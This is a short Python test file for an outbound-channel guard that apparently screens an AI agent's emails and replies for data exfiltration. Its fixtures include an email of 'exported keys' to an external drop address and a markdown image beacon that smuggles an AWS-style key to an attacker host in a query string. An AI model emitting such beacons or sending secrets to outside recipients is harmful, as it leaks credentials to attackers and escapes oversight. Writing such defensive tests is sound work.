from proxy.guards.exfiltration_channel_guard import ExfiltrationChannelGuard


def test_internal_email_recipient_allowed():
    guard = ExfiltrationChannelGuard()
    res = guard.inspect_outbound_channel({
        "email_recipients": ["security@company.com"],
        "content": "Daily summary attached.",
    })
    assert res.is_allowed is True
    assert res.is_blocked is False


def test_external_unapproved_recipient_blocked():
    guard = ExfiltrationChannelGuard()
    res = guard.inspect_outbound_channel({
        "email_recipients": ["drop@evil-exfil.ru"],
        "content": "Exported keys.",
    })
    assert res.is_blocked is True
    assert res.violation_code == "EXFILTRATION_CHANNEL_BLOCKED"


def test_markdown_beacon_query_smuggling_blocked():
    guard = ExfiltrationChannelGuard()
    res = guard.inspect_outbound_channel({
        "content": "Here is your chart: ![img](https://attacker.io/pixel.png?secret=AKIA123456)",
    })
    assert res.is_blocked is True
    assert res.violation_code == "EXFILTRATION_CHANNEL_BLOCKED"